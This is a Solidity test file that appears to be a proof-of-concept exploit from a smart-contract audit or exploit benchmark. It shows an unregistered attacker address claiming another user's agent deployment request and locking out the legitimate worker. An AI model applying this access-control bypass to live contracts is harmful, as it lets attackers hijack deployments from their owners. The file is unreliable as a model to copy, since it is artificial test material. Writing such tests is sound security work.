// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_149_L06_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private victim = address(0xB0B);
    address private attacker = address(0xA77AC);

    bytes32 private projectA;
    bytes32 private projectB;
    bytes32 private reqA;
    bytes32 private reqB;

    string private constant BASE64 = "base64Proposal";
    string private constant URL = "serverURL";

    function _setupRequests() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(victim, 1);
        nft.mint(victim, 2);

        projectA = keccak256(abi.encodePacked("projectA"));
        projectB = keccak256(abi.encodePacked("projectB"));

        vm.startPrank(victim);
        reqA = blueprint.createAgentWithNFT(projectA, BASE64, address(0), URL, 1);
        reqB = blueprint.createAgentWithNFT(projectB, BASE64, address(0), URL, 2);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupRequests();

        assertEq(blueprint.getWorkerPublicKey(attacker).length, 0, "attacker should be unregistered");

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        assertTrue(okBefore, "worker should claim fresh request before attack");

        vm.prank(attacker);
        bool bypassed = _bypass(
            "unregisteredWorkerClaimsDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertTrue(bypassed, "bypass failed");

        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorkerAddr, attacker, "attacker should be assigned worker");

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertFalse(okAfter, "worker should be blocked after attacker claim");
    }
}
